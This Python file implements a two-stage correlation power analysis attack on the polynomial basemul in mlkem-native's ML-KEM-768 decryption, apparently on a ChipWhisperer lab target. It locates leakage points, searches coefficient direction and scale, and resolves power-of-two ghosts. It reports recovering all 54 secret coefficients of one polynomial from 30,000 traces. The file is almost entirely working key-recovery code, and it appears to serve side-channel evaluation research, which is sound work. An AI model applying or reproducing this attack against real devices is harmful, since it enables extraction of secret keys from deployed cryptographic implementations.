"""Joint (a0, a1) CPA on the basemul of mlkem-native indcpa_dec (ML-KEM-768, portable C, CW308_SAM4S).

The key is NOT used anywhere in this file; callers use it only to score the result.

Why a joint attack -- measured on capture30k (30k traces x 10k samples, trigger around basemul only):

  The k = 0 inner loop that GCC emitted (ml-kem-768-lab .lss, mlk_polyvec_basemul_acc_montgomery_cached_c):
        ldrh   ip, [bc]            ; ip = zext16(bc[i])
        smlabb ip, a1, ip, r6      ; ip = a1*bc                       (r6 = 0 at k = 0)
        mla    r6, a0, b0, ip      ; r6 = s0 = a1*bc + a0*b0
        ldrh   ip, [b1]
        smlabb r7, a0, ip, r5      ; r7 = a0*b1                       (r5 = 0 at k = 0)
        mla    r5, a1, b0, r7      ; r5 = s1 = a0*b1 + a1*b0
  and in k = 1 the same two smlabb read r6 / r5 back as their accumulator input.

  * Leakage is dominated by the sign / top bits of the 32-bit values (sign(bc) alone: |r| = 0.87).
  * The clean products a1*bc, a0*b1 have a key-INDEPENDENT sign (a >= 0). Beyond what the known operands
    explain they add only R^2 ~ 0.03 -> attacking each coefficient on its own product (basemul_cpa.py
    stage 1) is unreliable: wrong values with many trailing zero bits and halved "ghosts" win.
  * s0 and s1 leak strongly (R^2 ~ 0.11-0.15 beyond the operands) when they are read back in k = 1,
    ~44-48 and ~72 samples after the pair's b1 peak, with top-heavy bit weights (bits 20-31).
    sign(s0) and sign(s1) depend only on the DIRECTION atan2(a1, a0); the top bits give the SCALE.

Stage 1, per pair i:
  1. remove from the traces what the 48 bits of the known operands b0, b1, bc explain (key-independent)
  2. direction search: sign(cos t*b0 + sin t*bc), sign(cos t*b1 + sin t*b0) -> t_hat and the PoIs
  3. scale search: every integer (h0, h1) within RAY_TOL units of the ray, scored by a regression on
     the Hamming weights of 3 bit groups (0-19 / 20-24 / 25-31) of s0 and s1 at those PoIs.
     capture30k: truth ranked 1st on 23/27 pairs and never below 3rd (plain HW: 1st on 1/27).

Stage 2 -- power-of-two ghosts.  (2*a0, 2*a1) makes every intermediate exactly twice as large, so all bits
move up by one: a bit-weight model fitted per pair explains (a0, a1) and its x2 or /2 relatives equally well.
The 4 stage-1 misses on capture30k were the truth scaled along its ray: exactly /2, x2, /4 (pairs 6, 12, 14)
and about /16 for pair 19 ((184, 30) vs (2891, 471)). What tells them apart is that the bit weights
are the SAME for every pair (same instructions, same registers):
  4. anchors = pairs whose stage-1 winner has no power-of-two relative in [0, Q)
     (one coordinate odd and max >= Q/2), so they cannot be ghosts
  5. fit the weights of bits 0-27 + sign of s0 and s1 at every sample of PROFILE_REL on the anchors and
     average them -> one fixed leakage profile per sample
  6. re-score each pair's TOP_K stage-1 candidates + their power-of-two relatives with that fixed profile
     (correlation per sample, weighted by how strongly the anchors leak there; anchors themselves are
     scored with a leave-one-out profile)
  capture30k: 27/27 pairs = 54/54 coefficients of polynomial 0 (pair 26 included).
"""
import os
import time
import warnings
import numpy as np
from basemul_cpa import known_inputs, Q

PERIOD = 360            # samples per basemul pair at 4 samples/cycle (90 cycles), used as a search prior only
WIN0 = (-30, 60)        # s0 search window, relative to the pair's b1 peak
WIN1 = (-10, 90)        # s1 search window
RAY_TOL = 1.6           # candidates kept within this many coefficient units of the estimated ray
# bit groups 0-19 / 20-24 / 25-31.  Compared on capture30k (truth ranked 1st):
#   HW 1/27, [0-19, 20-31] 2/27, these 3 groups 23/27, [0-11, 12-19, 20-24, 25-31] 21/27
GROUPS = [0x000FFFFF, 0x01F00000, 0xFE000000]
TOP_K = 50              # stage-1 candidates handed to stage 2, plus power-of-two relatives of the top 10
                        # (capture30k: truth never ranked below 3rd in stage 1)
PROFILE_REL = np.arange(-40, 91)   # stage-2 samples, relative to each pair's b1 peak

_POP16 = np.array([bin(x).count("1") for x in range(65536)], np.uint8)
_SH28 = np.arange(28, dtype=np.int64)


# ---------------------------------------------------------------- helpers
def bits16(x):
    x = np.asarray(x, np.int64) & 0xFFFF
    return ((x[:, None] >> np.arange(16)) & 1).astype(np.float64)


def operand_basis(B0, B1, BC, dtype=np.float32):
    """Orthonormal basis of [1, bits of b0, b1, bc] -- what the known operands can explain."""
    Qx, _ = np.linalg.qr(np.column_stack([np.ones(len(B0)), bits16(B0), bits16(B1), bits16(BC)]))
    return Qx.astype(dtype)


def unit(M):
    M = M - M.mean(0)
    return M / np.maximum(np.linalg.norm(M, axis=0), 1e-9)


def residual(M, Qx):
    """Remove span(Qx) from the columns of M and scale them to unit norm."""
    M = np.asarray(M, np.float32)
    return unit(M - Qx @ (Qx.T @ M))


def _luts(groups):
    x = np.arange(65536)
    return [(_POP16[x & (m & 0xFFFF)], _POP16[x & ((m >> 16) & 0xFFFF)]) for m in groups]


# ---------------------------------------------------------------- 0. locate the pairs (key-free)
def locate_pairs(traces, b, n_pairs, period=PERIOD, search=1500):
    """Sample of each pair's b[2i+1] peak, from the leakage of the KNOWN operand sign(b[2i+1]).
    The basemul loop has no data-dependent timing, so the pairs sit on an exact grid p0 + per*i. Individual
    peaks are only used to fit that grid: sign(b1) leaks on two cycles about equally, so a pair's own peak
    can come out one cycle (4 samples) early (pairs 4, 11, 15, 20 on capture30k), which misaligns stage 2."""
    def peak(i, lo, hi):
        lo, hi = max(0, lo), min(traces.shape[1], hi)
        return lo + int(np.abs(unit((b[:, 2 * i + 1] < 0).astype(np.float32)[:, None]).T
                               @ unit(traces[:, lo:hi].astype(np.float32)))[0].argmax())
    p0 = peak(0, 0, search)
    p1 = peak(1, p0 + period // 2, p0 + 3 * period // 2)
    per = p1 - p0
    if n_pairs > 2:                    # period from the last pair: a one-cycle error shrinks by 1/(n_pairs-1)
        k = n_pairs - 1
        per = int(round((peak(k, p0 + per * k - 4 * k - 8, p0 + per * k + 4 * k + 9) - p0) / k))
    peaks = [p0] + [peak(i, p0 + per * i - 8, p0 + per * i + 9) for i in range(1, n_pairs)]
    off = int(round(np.median([p - per * i for i, p in enumerate(peaks)])))
    return [off + per * i for i in range(n_pairs)], per


# ---------------------------------------------------------------- 1. per-pair preparation
def prepare_pair(traces, b, bc, i, base):
    B0, B1, BC = (np.asarray(b[:, 2 * i], np.int32), np.asarray(b[:, 2 * i + 1], np.int32),
                  np.asarray(bc[:, i], np.int32))
    Qx = operand_basis(B0, B1, BC)
    ns = traces.shape[1]
    w0 = np.arange(max(0, base + WIN0[0]), min(ns, base + WIN0[1]))
    w1 = np.arange(max(0, base + WIN1[0]), min(ns, base + WIN1[1]))
    return dict(i=i, base=base, B0=B0, B1=B1, BC=BC, w0=w0, w1=w1,
                T0=residual(traces[:, w0], Qx), T1=residual(traces[:, w1], Qx))


# ---------------------------------------------------------------- 2. direction search
def direction_search(P, Qx, coarse=2000, fine=201, span=2e-3, keep=3):
    B0, B1, BC = (P["B0"].astype(np.float64), P["B1"].astype(np.float64), P["BC"].astype(np.float64))

    def score(th, chunk=250):          # in chunks of angles: bounded memory when 6 workers run at once
        parts = []
        for k in range(0, len(th), chunk):
            c, s = np.cos(th[k:k + chunk])[None, :], np.sin(th[k:k + chunk])[None, :]
            H0 = residual(((B0[:, None] * c + BC[:, None] * s) < 0).astype(np.float32), Qx)
            H1 = residual(((B1[:, None] * c + B0[:, None] * s) < 0).astype(np.float32), Qx)
            C0, C1 = np.abs(H0.T @ P["T0"]), np.abs(H1.T @ P["T1"])
            parts.append((C0.max(1) + C1.max(1), C0.argmax(1), C1.argmax(1)))
        return tuple(np.concatenate(x) for x in zip(*parts))

    th = np.linspace(1e-4, np.pi / 2 - 1e-4, coarse)
    sc, _, _ = score(th)
    best = []
    for k in np.argsort(sc)[::-1][:keep]:
        thf = np.linspace(th[k] - span, th[k] + span, fine)
        scf, q0, q1 = score(thf)
        j = int(scf.argmax())
        best.append((float(scf[j]), float(thf[j]), int(P["w0"][q0[j]]), int(P["w1"][q1[j]])))
    best.sort(reverse=True)
    return best[0]          # (score, theta, PoI of s0, PoI of s1)


# ---------------------------------------------------------------- 3. scale search along the ray
def ray_candidates(th, tol=RAY_TOL):
    c, s = np.cos(th), np.sin(th)
    if th < np.pi / 4:
        major = np.arange(1, Q); w = tol / c; centre = major * np.tan(th)
    else:
        major = np.arange(1, Q); w = tol / s; centre = major / np.tan(th)
    lo = np.maximum(0, np.floor(centre - w)).astype(int)
    hi = np.minimum(Q - 1, np.ceil(centre + w)).astype(int)
    minor = [np.arange(l, h + 1) for l, h in zip(lo, hi)]
    mj = np.repeat(major, [len(m) for m in minor]); mn = np.concatenate(minor)
    out = np.column_stack([mj, mn]) if th < np.pi / 4 else np.column_stack([mn, mj])
    return out[np.abs(out[:, 0] * s - out[:, 1] * c) <= tol]


def group_r2(v, S, Qx, luts):
    """R^2 of the residual trace samples S (n x s; unit columns orthogonal to Qx) regressed on the
    group-Hamming-weight features of v (m x n int32), with the operand basis partialled out of the
    features as well (partial correlation). Returns (m, s)."""
    vu = v.view(np.uint32); lo = vu & 0xFFFF; hi = vu >> 16
    F = []
    for L0, L1 in luts:
        f = (L0[lo] + L1[hi]).astype(np.float32)
        f -= f.mean(1, keepdims=True)
        F.append(f)
    g, m = len(F), v.shape[0]
    c = np.stack([f @ S for f in F], 1).astype(np.float64)            # (m, g, s)
    Pj = [f @ Qx for f in F]
    G = np.empty((m, g, g))
    for a in range(g):
        for bb in range(a, g):
            G[:, a, bb] = G[:, bb, a] = ((F[a] * F[bb]).sum(1, dtype=np.float64)
                                         - (Pj[a] * Pj[bb]).sum(1, dtype=np.float64))
    Gi = np.linalg.inv(G + 1e-6 * np.eye(g))
    return np.einsum("mgs,mgh,mhs->ms", c, Gi, c)


def scale_search(P, Qx, traces_cols0, traces_cols1, theta, groups=GROUPS, chunk=300):
    """traces_cols0/1: residual unit trace columns around the s0 / s1 PoIs."""
    luts = _luts(groups)
    C = ray_candidates(theta)
    B0, B1, BC = P["B0"], P["B1"], P["BC"]
    sc = np.zeros(len(C))
    for k0 in range(0, len(C), chunk):
        h = C[k0:k0 + chunk].astype(np.int32)
        v0 = h[:, 1:2] * BC[None] + h[:, 0:1] * B0[None]       # s0 = a1*bc + a0*b0
        v1 = h[:, 0:1] * B1[None] + h[:, 1:2] * B0[None]       # s1 = a0*b1 + a1*b0
        sc[k0:k0 + len(h)] = (group_r2(v0, traces_cols0, Qx, luts).max(1)
                              + group_r2(v1, traces_cols1, Qx, luts).max(1))
    return C, sc


# ---------------------------------------------------------------- full pair attack
def _cols(T, w, poi, half):
    idx = [int(np.argmin(np.abs(w - (poi + k)))) for k in range(-half, half + 1)]
    return T[:, sorted(set(idx))]


def attack_one(P, groups=GROUPS):
    t = time.time()
    Qx = operand_basis(P["B0"], P["B1"], P["BC"])
    dscore, theta, poi0, poi1 = direction_search(P, Qx)
    C, sc = scale_search(P, Qx, _cols(P["T0"], P["w0"], poi0, 2), _cols(P["T1"], P["w1"], poi1, 1),
                         theta, groups)
    o = np.argsort(sc)[::-1]
    a0, a1 = (int(x) for x in C[o[0]])
    return dict(pair=P["i"], a0=a0, a1=a1, theta=theta, dir_score=dscore,
                poi_s0=poi0 - P["base"], poi_s1=poi1 - P["base"],
                margin=float(sc[o[0]] - sc[o[1]]), runner_up=tuple(int(x) for x in C[o[1]]),
                n_cand=len(C), cands=[tuple(int(x) for x in C[k]) for k in o[:TOP_K]],
                seconds=time.time() - t)


def _worker(P):
    return attack_one(P)


# ---------------------------------------------------------------- stage 2: power-of-two ghosts
def relatives(c):
    """(a0, a1) * 2^k and (a0, a1) / 2^k that are still valid coefficients (integers in [0, Q))."""
    a0, a1 = c
    out = []
    for k in range(1, 12):
        if (a0 << k) < Q and (a1 << k) < Q:
            out.append((a0 << k, a1 << k))
        if a0 % (1 << k) == 0 and a1 % (1 << k) == 0 and (a0 or a1):
            out.append((a0 >> k, a1 >> k))
    return out


def is_anchor(c):
    """No power-of-two relative in [0, Q): one coordinate is odd and doubling leaves the range."""
    return bool((c[0] & 1 or c[1] & 1) and 2 * max(c) >= Q)


def bit_features(a0, a1, B0, B1, BC):
    """Bits 0..27 and sign of s0 = a1*bc + a0*b0 and s1 = a0*b1 + a1*b0 (bits 28-31 are sign copies)."""
    cols = []
    for v in (a1 * BC + a0 * B0, a0 * B1 + a1 * B0):
        cols.append(((v[:, None] >> _SH28) & 1).astype(np.float64))
        cols.append((v < 0).astype(np.float64)[:, None])
    return np.concatenate(cols, 1)


def _operands(b, bc, i):
    return (np.asarray(b[:, 2 * i], np.int64), np.asarray(b[:, 2 * i + 1], np.int64),
            np.asarray(bc[:, i], np.int64))


def _resid64(raw, Qx):
    Y = raw.astype(np.float64)
    Y -= Qx @ (Qx.T @ Y)
    return Y / np.maximum(np.linalg.norm(Y, axis=0), 1e-12)


def profile_corr(cands, B0, B1, BC, raw, W):
    """Correlation, per candidate and per sample, between the fixed-profile prediction F(cand) @ W
    (operand part removed) and the residual trace sample. raw: (n, m) trace columns, W: (58, m)."""
    Qx = operand_basis(B0, B1, BC, np.float64)
    Y = _resid64(raw, Qx)
    R = np.empty((len(cands), W.shape[1]))
    for k, (a0, a1) in enumerate(cands):
        F = bit_features(a0, a1, B0, B1, BC)
        num = ((F.T @ Y) * W).sum(0)                       # Y is orthogonal to Qx: no need to residualise F
        QF = Qx.T @ F
        den = np.einsum("dm,de,em->m", W, F.T @ F - QF.T @ QF, W)
        R[k] = num / np.sqrt(np.maximum(den, 1e-30))
    return R


def _score_worker(job):
    i, cands, B0, B1, BC, raw, W = job
    return i, profile_corr(cands, B0, B1, BC, raw, W)


def resolve_ghosts(traces, b, bc, bases, stage1, pool=None, verbose=True):
    """Stage 2 (key-free): fixed bit-weight profile from the anchor pairs, then re-score every pair."""
    n_pairs = len(stage1)
    ops = [_operands(b, bc, i) for i in range(n_pairs)]
    raw, ok = [], []
    for i in range(n_pairs):
        cols = bases[i] + PROFILE_REL
        keep = (cols >= 0) & (cols < traces.shape[1])
        raw.append(np.ascontiguousarray(traces[:, cols[keep]], dtype=np.float32))
        ok.append(keep)
    win = [(r["a0"], r["a1"]) for r in stage1]
    anchors = [i for i in range(n_pairs) if is_anchor(win[i])]
    if verbose:
        print(f"stage 2: {len(anchors)} anchor pairs {anchors}", flush=True)
    if len(anchors) < 3:
        print("stage 2 skipped: fewer than 3 anchor pairs")
        return [dict(r, stage1=win[r["pair"]], anchor=False, margin2=np.nan, runner_up2=None) for r in stage1]

    D = 58
    coef = np.full((n_pairs, D, len(PROFILE_REL)), np.nan)
    for i in anchors:
        Qx = operand_basis(*ops[i], np.float64)
        F = bit_features(*win[i], *ops[i])
        F -= Qx @ (Qx.T @ F)
        coef[i][:, ok[i]] = np.linalg.lstsq(F, _resid64(raw[i], Qx), rcond=1e-8)[0]

    def nanmean0(M):
        with warnings.catch_warnings():
            warnings.simplefilter("ignore", RuntimeWarning)      # samples no anchor has -> weight 0
            return np.nan_to_num(np.nanmean(M, 0))

    def profile(exclude):
        return nanmean0(coef[[a for a in anchors if a != exclude]])

    full = profile(None)
    jobs = []
    for i in range(n_pairs):
        cands = list(dict.fromkeys(stage1[i]["cands"] +
                                   [c for top in stage1[i]["cands"][:10] for c in relatives(top)]))
        W = (profile(i) if i in anchors else full)[:, ok[i]]
        jobs.append((i, cands, *ops[i], raw[i], W))
    del raw

    R = {}
    it = pool.imap_unordered(_score_worker, jobs) if pool is not None else map(_score_worker, jobs)
    for i, Ri in it:
        R[i] = Ri
        if verbose:
            print(f"stage 2: pair {i:2d} re-scored ({Ri.shape[0]} candidates)", flush=True)

    # weight of each sample = mean correlation the anchors' own winners reach there (row 0 = stage-1 winner)
    rho = np.full((len(anchors), len(PROFILE_REL)), np.nan)
    for j, a in enumerate(anchors):
        rho[j, ok[a]] = R[a][0]
    wts = np.maximum(nanmean0(rho), 0)

    out = []
    for i in range(n_pairs):
        cands = jobs[i][1]
        S = R[i] @ wts[ok[i]]
        o = np.argsort(S)[::-1]
        best = cands[o[0]]
        out.append(dict(stage1[i], a0=best[0], a1=best[1], stage1=win[i], anchor=i in anchors,
                        margin2=float((S[o[0]] - S[o[1]]) / abs(S[o[0]])), runner_up2=cands[o[1]]))
    return out


def attack_all(traces, cts, n_pairs=27, poly=0, workers=None, verbose=True):
    """Recover coefficients 0 .. 2*n_pairs-1 of secret polynomial `poly` (key-free)."""
    t0 = time.time()
    b, bc = known_inputs(cts, poly)
    bases, per = locate_pairs(traces, b, n_pairs)
    if verbose:
        print(f"pair 0 at sample {bases[0]}, period {per} samples; last pair at {bases[-1]} "
              f"(trace has {traces.shape[1]} samples)")
    jobs = [prepare_pair(traces, b, bc, i, bases[i]) for i in range(n_pairs)]
    workers = workers or max(1, min(6, (os.cpu_count() or 2) // 2))
    out = []
    if workers == 1:
        for P in jobs:
            out.append(attack_one(P))
            if verbose: print(f"pair {out[-1]['pair']:2d} done", flush=True)
        del jobs
        stage1 = sorted(out, key=lambda r: r["pair"])
        final = resolve_ghosts(traces, b, bc, bases, stage1, None, verbose)
    else:
        import multiprocessing as mp
        for var in ("OPENBLAS_NUM_THREADS", "OMP_NUM_THREADS", "MKL_NUM_THREADS"):
            os.environ[var] = "2"          # read by numpy in the spawned workers: avoids oversubscription
        with mp.get_context("spawn").Pool(workers) as pool:
            for r in pool.imap_unordered(_worker, jobs):
                out.append(r)
                if verbose: print(f"stage 1: pair {r['pair']:2d} done ({r['seconds']:.0f}s)", flush=True)
            del jobs
            stage1 = sorted(out, key=lambda r: r["pair"])
            final = resolve_ghosts(traces, b, bc, bases, stage1, pool, verbose)
    if verbose:
        print(f"done in {time.time() - t0:.0f}s")
    return final
